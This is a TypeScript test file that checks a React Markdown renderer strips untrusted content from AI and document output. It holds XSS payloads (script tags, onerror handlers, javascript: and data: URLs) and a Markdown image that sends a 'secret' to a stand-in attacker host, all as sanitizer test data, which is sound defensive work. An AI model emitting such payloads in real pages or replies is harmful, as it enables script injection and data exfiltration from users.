// Markdown from Claude and from documents is untrusted. These render it to HTML and
// check that nothing executable, and nothing that loads a URL by itself, survives.

import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";

import Markdown from "./Markdown";

const render = (text: string, inline = false) =>
  renderToStaticMarkup(<Markdown text={text} inline={inline} />);

describe("Markdown sanitizing", () => {
  it.each([
    ["script tag", "<script>alert(1)</script>"],
    ["img with onerror", '<img src="x" onerror="alert(1)">'],
    ["iframe", '<iframe src="https://attacker.example"></iframe>'],
    ["anchor with javascript href", '<a href="javascript:alert(1)">click</a>'],
    ["inline event handler", '<div onclick="alert(1)">hi</div>'],
    ["style tag", "<style>body{display:none}</style>"],
  ])("never renders raw HTML: %s", (_name, html) => {
    const output = render(`Before ${html} after`);
    expect(output).not.toMatch(/<(script|img|iframe|style|div onclick)/i);
    expect(output).not.toMatch(/<a [^>]*href="javascript:/i);
    expect(output).not.toMatch(/\son\w+="/i);
  });

  it("drops Markdown images, which would load a URL without a click", () => {
    const output = render("Data: ![x](https://attacker.example/collect?q=secret)");
    expect(output).not.toContain("<img");
    expect(output).not.toContain("attacker.example");
  });

  it("drops images in inline mode too", () => {
    expect(render("![x](https://attacker.example/p.png)", true)).not.toContain("<img");
  });

  it.each([
    "javascript:alert(1)",
    "JaVaScRiPt:alert(1)",
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    "vbscript:msgbox(1)",
  ])("removes unsafe link URL %s", (url) => {
    const output = render(`[click](${url})`);
    expect(output).not.toMatch(/href="(javascript|data|vbscript):/i);
    expect(output).toContain("click");
  });

  it("keeps https links, opening them without a referrer or opener", () => {
    const output = render("[policy](https://example.com/policy)");
    expect(output).toContain('href="https://example.com/policy"');
    expect(output).toContain('target="_blank"');
    expect(output).toContain('rel="noopener noreferrer nofollow"');
  });

  it("renders ordinary Markdown", () => {
    const output = render("## Daily limits\n- Hotel: **$250** per night\n- Meals: $75");
    expect(output).toContain("<h2>Daily limits</h2>");
    expect(output).toContain("<strong>$250</strong>");
    expect(output.match(/<li>/g)).toHaveLength(2);
  });

  it("keeps only inline elements in inline mode, with their text", () => {
    const output = render("# Title\n\n- an **item**", true);
    expect(output).not.toMatch(/<(h1|ul|li|p)>/);
    expect(output).toContain("Title");
    expect(output).toContain("<strong>item</strong>");
  });
});
